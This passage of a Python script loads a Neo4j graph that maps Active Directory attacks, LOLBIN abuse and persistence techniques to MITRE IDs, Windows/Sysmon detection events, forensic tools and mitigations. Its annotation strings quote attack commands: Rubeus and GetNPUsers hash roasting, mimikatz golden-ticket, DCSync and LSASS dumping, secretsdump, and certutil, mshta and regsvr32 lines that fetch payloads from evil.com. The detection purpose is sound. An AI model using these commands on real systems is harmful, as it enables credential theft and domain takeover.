          context="GetNPUsers.py DOMAIN/ -dc-ip DC_IP -usersfile users.txt -format hashcat")
merge_rel(db, "AttackTechnique", "ASREPRoasting", "USES", "Tool", "Rubeus",
          context="Rubeus.exe asreproast /format:hashcat /outfile:asrep_hashes.txt")
merge_rel(db, "AttackTechnique", "ASREPRoasting", "DETECTED_BY", "EventID", "EventID_4768",
          context="Event 4768 with Pre_Authentication_Type 0 indicates AS-REP Roasting target")

# ── Golden/Silver Ticket
merge_rel(db, "AttackTechnique", "GoldenTicket", "IMPLEMENTS", "MitreTechnique", "T1558.001",
          context="Forged TGT signed with KRBTGT hash grants any privilege, persists until KRBTGT rotated twice")
merge_rel(db, "AttackTechnique", "GoldenTicket", "REQUIRES", "AttackTechnique", "DCSync",
          context="DCSync extracts KRBTGT hash needed for Golden Ticket forgery")
merge_rel(db, "AttackTechnique", "GoldenTicket", "USES", "Tool", "Mimikatz",
          context="mimikatz kerberos::golden /domain: /sid: /rc4:KRBTGT_HASH /user: /ptt")
merge_rel(db, "AttackTechnique", "SilverTicket", "IMPLEMENTS", "MitreTechnique", "T1558.002",
          context="Forged TGS bypasses DC entirely. No Event 4769 generated on DC - stealthier")

# ── DCSync
merge_rel(db, "AttackTechnique", "DCSync", "IMPLEMENTS", "MitreTechnique", "T1003.006",
          context="Abuses MS-DRSR replication protocol to extract all password hashes without code on DC")
merge_rel(db, "AttackTechnique", "DCSync", "USES", "Tool", "Mimikatz",
          context="mimikatz lsadump::dcsync /domain: /user:krbtgt extracts KRBTGT hash")
merge_rel(db, "AttackTechnique", "DCSync", "USES", "Tool", "Impacket",
          context="impacket-secretsdump DOMAIN/Admin:Password@DC_IP -just-dc-ntlm")
merge_rel(db, "AttackTechnique", "DCSync", "DETECTED_BY", "EventID", "EventID_4662",
          context="Event 4662 with DRS GUID 1131f6aa from non-DC machine = DCSync attack")

# ── Credential Dumping
merge_rel(db, "AttackTechnique", "CredentialDumping", "IMPLEMENTS", "MitreTechnique", "T1003.001",
          context="LSASS memory extraction: Mimikatz sekurlsa::logonpasswords, procdump, comsvcs MiniDump")
merge_rel(db, "AttackTechnique", "CredentialDumping", "USES", "Tool", "Mimikatz",
          context="Mimikatz sekurlsa::logonpasswords extracts plaintext credentials and NTLM hashes from LSASS")
merge_rel(db, "AttackTechnique", "CredentialDumping", "DETECTED_BY", "SysmonEvent", "SysmonEvent_10",
          context="Sysmon Event 10 GrantedAccess 0x1010 on lsass.exe = Mimikatz LSASS access")
merge_rel(db, "AttackTechnique", "CredentialDumping", "PRODUCES", "ForensicArtifact", "LSSADump",
          context="LSASS dump file lsass.dmp contains hashes and plaintext passwords for offline analysis")

# ── LOLBINs
merge_rel(db, "Tool", "Certutil", "IMPLEMENTS", "MitreTechnique", "T1140",
          context="certutil -decode decodes base64 payloads bypassing AV signatures")
merge_rel(db, "Tool", "Certutil", "IMPLEMENTS", "MitreTechnique", "T1105",
          context="certutil -urlcache -split -f http://evil.com/payload.exe downloads remote files")
merge_rel(db, "Tool", "Certutil", "CLASSIFIED_AS", "AttackTechnique", "LOLBinExecution",
          context="Certutil is a signed Windows binary enabling T1218 proxy execution")
merge_rel(db, "Tool", "Certutil", "DETECTED_BY", "SysmonEvent", "SysmonEvent_3",
          context="Sysmon Event 3 detects certutil.exe making outbound network connections to C2")
merge_rel(db, "Tool", "MSHTA", "IMPLEMENTS", "MitreTechnique", "T1218.005",
          context="mshta.exe http://evil.com/payload.hta executes remote HTA with full OS access")
merge_rel(db, "Tool", "Regsvr32", "IMPLEMENTS", "MitreTechnique", "T1218.010",
          context="Squiblydoo: regsvr32 /s /u /i:http://evil.sct scrobj.dll bypasses AppLocker")
merge_rel(db, "Tool", "Rundll32", "IMPLEMENTS", "MitreTechnique", "T1218.011",
          context="rundll32 executes malicious DLLs and javascript: inline code for proxy execution")

# ── Persistence
merge_rel(db, "AttackTechnique", "RegistryRunKeys", "IMPLEMENTS", "MitreTechnique", "T1547.001",
          context="HKCU/HKLM Run keys execute malware at logon. Sysmon Event 13 alerts on changes")
merge_rel(db, "AttackTechnique", "RegistryRunKeys", "DETECTED_BY", "SysmonEvent", "SysmonEvent_13",
          context="Sysmon Event 13 triggers on Registry value set in Run key paths")
merge_rel(db, "AttackTechnique", "ScheduledTaskPersistence", "IMPLEMENTS", "MitreTechnique", "T1053.005",
          context="schtasks /create /ru SYSTEM for privileged persistent execution")
merge_rel(db, "AttackTechnique", "ScheduledTaskPersistence", "DETECTED_BY", "EventID", "EventID_4698",
          context="Event 4698 logs every scheduled task creation with task XML content")
merge_rel(db, "AttackTechnique", "WMIPersistence", "IMPLEMENTS", "MitreTechnique", "T1546.003",
          context="WMI EventFilter+CommandLineEventConsumer persists in repository, survives reboots")
merge_rel(db, "AttackTechnique", "WMIPersistence", "DETECTED_BY", "SysmonEvent", "SysmonEvent_19",
          context="Sysmon Events 19/20/21 detect WMI EventFilter, Consumer, and Binding creation")
merge_rel(db, "AttackTechnique", "ServicePersistence", "IMPLEMENTS", "MitreTechnique", "T1543.003",
          context="sc create installs malicious service as SYSTEM-level persistence")
merge_rel(db, "AttackTechnique", "ServicePersistence", "DETECTED_BY", "EventID", "EventID_7045",
          context="Event 7045 records every new service install with binary path - non-standard path = IOC")

# ── Network Forensics
merge_rel(db, "AttackTechnique", "DNSTunneling", "IMPLEMENTS", "MitreTechnique", "T1071.004",
          context="DNS tunneling encodes C2 data in subdomains. dnscat2, iodine bypass HTTP proxies")
merge_rel(db, "AttackTechnique", "DNSTunneling", "DETECTED_BY", "DetectionTechnique", "DNSTunnelingDetection",
          context="High-entropy subdomains >40 chars, bulk TXT queries, >1000 queries/hour indicate tunneling")
merge_rel(db, "AttackTechnique", "DNSTunneling", "DETECTED_BY", "Tool", "Zeek",
          context="Zeek dns.log shows all queries with NXDOMAIN rate analysis and response size anomalies")
merge_rel(db, "DetectionTechnique", "PCAPAnalysis", "USES", "Tool", "Wireshark",
          context="Wireshark filters: ssl.handshake.type==1 for JA3, ntlmssp for credentials")
merge_rel(db, "DetectionTechnique", "PCAPAnalysis", "USES", "Tool", "Tcpdump",
          context="tcpdump -i eth0 -w capture.pcap captures all traffic for retrospective analysis")
merge_rel(db, "DetectionTechnique", "PCAPAnalysis", "USES", "Tool", "Zeek",
          context="Zeek generates structured conn.log, dns.log, ssl.log, http.log from PCAP or live traffic")

# ── Forensics Tools
merge_rel(db, "ForensicsTool", "Volatility", "DETECTS", "AttackTechnique", "CredentialDumping",
          context="Volatility hashdump plugin extracts SAM hashes from memory. netstat finds active C2 connections")
merge_rel(db, "ForensicsTool", "Volatility_Malfind", "DETECTS", "MitreTechnique", "T1055",
          context="malfind identifies injected PE headers and RWX shellcode regions in process memory")
merge_rel(db, "ForensicsTool", "Volatility_PsScan", "DETECTS", "MitreTechnique", "T1014",
          context="psscan vs pslist discrepancy reveals DKOM rootkit hiding processes from linked list")
merge_rel(db, "ForensicsTool", "YARA", "DETECTS", "Malware", "CobaltStrike",
          context="YARA rule on ReflectiveLoader string and PE header detects CobaltStrike beacon DLL")
merge_rel(db, "ForensicsTool", "YARA", "DETECTS", "Tool", "Mimikatz",
          context="YARA rule on sekurlsa::logonpasswords string detects Mimikatz variants")
merge_rel(db, "ForensicsTool", "FTKImager", "EXTRACTS", "ForensicArtifact", "LSSADump",
          context="FTK Imager acquires disk images preserving LSASS dump files and memory for analysis")
merge_rel(db, "ForensicsTool", "Autopsy", "ANALYZES", "ForensicArtifact", "Prefetch",
          context="Autopsy parses Prefetch files to establish execution timeline for incident reconstruction")
merge_rel(db, "ForensicArtifact", "Prefetch", "EVIDENCES", "MitreTechnique", "T1059",
          context="Prefetch records execution of cmd.exe, powershell.exe, certutil.exe with timestamps")
merge_rel(db, "ForensicArtifact", "Amcache", "EVIDENCES", "AttackTechnique", "LOLBinExecution",
          context="Amcache records LOLBIN execution metadata including SHA1 hash even after file deletion")

# ── Sysmon relationships
merge_rel(db, "SysmonEvent", "SysmonEvent_10", "DETECTS", "AttackTechnique", "CredentialDumping",
          context="Sysmon Event 10 on lsass.exe with GrantedAccess 0x1010 = Mimikatz. 0x1fffff = procdump")
merge_rel(db, "SysmonEvent", "SysmonEvent_8", "DETECTS", "MitreTechnique", "T1055",
          context="CreateRemoteThread from suspicious process into svchost/lsass = process injection")
merge_rel(db, "SysmonEvent", "SysmonEvent_1", "ENABLES", "DetectionTechnique", "ParentChildAnalysis",
          context="Sysmon Event 1 includes ParentImage and ParentGUID for full process tree reconstruction")
merge_rel(db, "SysmonEvent", "SysmonEvent_1", "ENABLES", "DetectionTechnique", "CommandLineAuditing",
          context="Sysmon Event 1 CommandLine field captures full arguments including encoded PowerShell")
merge_rel(db, "DetectionTechnique", "SigmaRules", "CONSUMES", "SysmonEvent", "SysmonEvent_1",
          context="Sigma rules targeting EventID 1 detect LOLBIN abuse, encoded commands, suspicious parents")
merge_rel(db, "DetectionTechnique", "SigmaRules", "MAPS_TO", "MitreTechnique", "T1059",
          context="Sigma rules directly reference MITRE ATT&CK IDs in metadata for technique mapping")

# ── Event IDs → Techniques
merge_rel(db, "EventID", "EventID_4624", "DETECTS", "AttackTechnique", "PassTheHash",
          context="Event 4624 LogonType 3 + NTLM auth package from unexpected source = Pass-the-Hash")
merge_rel(db, "EventID", "EventID_4625", "DETECTS", "MitreTechnique", "T1110.003",
          context="Bulk Event 4625 with low count per account across many users = password spraying")
merge_rel(db, "EventID", "EventID_4688", "DETECTS", "AttackTechnique", "LOLBinExecution",
          context="Event 4688 CommandLine field detects certutil -urlcache, mshta http://, regsvr32 /i: patterns")
merge_rel(db, "EventID", "EventID_4769", "DETECTS", "AttackTechnique", "Kerberoasting",
          context="Event 4769 Ticket_Encryption_Type 0x17 RC4 from user account = Kerberoasting")
merge_rel(db, "EventID", "EventID_7045", "DETECTS", "AttackTechnique", "ServicePersistence",
          context="Event 7045 with non-standard binary path indicates malicious service installation")

# ── Defenses extended
merge_rel(db, "ThreatType", "Ransomware", "MITIGATED_BY", "DefenseMeasure", "OfflineBackup",
          context="Immutable offline backups enable recovery from ransomware without paying ransom")
merge_rel(db, "ThreatType", "Ransomware", "MITIGATED_BY", "DefenseMeasure", "EDRMonitoring",
          context="EDR detects ransomware via file I/O behavioral patterns and vssadmin execution")
merge_rel(db, "Vulnerability", "EternalBlue", "MITIGATED_BY", "DefenseMeasure", "SMBv1Disabled",
          context="Disabling SMBv1 eliminates the EternalBlue attack surface entirely")
merge_rel(db, "Vulnerability", "EternalBlue", "MITIGATED_BY", "DefenseMeasure", "PatchManagement",
          context="MS17-010 security patch closes the EternalBlue vulnerability")
merge_rel(db, "AttackTechnique", "PassTheHash", "MITIGATED_BY", "DefenseMeasure", "MFAEnforcement",
          context="Credential Guard and Protected Users group prevent NTLM hash extraction from LSASS")
merge_rel(db, "AttackTechnique", "LateralMovement", "MITIGATED_BY", "DefenseMeasure", "NetworkSegmentation",
          context="Microsegmentation and workstation-to-workstation SMB blocking prevent lateral movement")

print("✅ Neo4j enriched graph stored!")
print(f"   Nodes: {db.get_stats()['nodes']} | Relationships: {db.get_stats()['relationships']}")

db.close()
print("\n🚀 INGESTION COMPLETED SUCCESSFULLY")